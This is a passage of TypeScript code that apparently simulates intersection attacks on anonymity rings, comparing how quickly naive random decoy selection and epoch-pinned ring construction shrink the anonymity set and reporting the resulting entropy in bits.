      [copy[i], copy[j]] = [copy[j], copy[i]];
    }
    const b1 = new Set<string>([target, ...copy.slice(0, k - 1)]);
    if (naiveSet === null) {
      naiveSet = b1;
    } else {
      const next = new Set<string>();
      for (const x of naiveSet) if (b1.has(x)) next.add(x);
      naiveSet = next;
    }

    const ring = buildEpochPinnedRingBrowser(target, salt, epochId, k);
    sampleRing = ring;
    const b2 = new Set<string>(ring.shuffledAddresses);
    if (pinnedSet === null) {
      pinnedSet = b2;
    } else {
      const next = new Set<string>();
      for (const x of pinnedSet) if (b2.has(x)) next.add(x);
      pinnedSet = next;
    }
  }

  const naiveSize = naiveSet?.size ?? 1;
  const pinnedSize = pinnedSet?.size ?? k;

  return {
    k,
    refreshes,
    naiveSize,
    naiveEntropyBits: Number(Math.log2(Math.max(1, naiveSize)).toFixed(3)),
    pinnedSize,
    pinnedEntropyBits: Number(Math.log2(Math.max(1, pinnedSize)).toFixed(3)),
    sampleRing,
  };
}
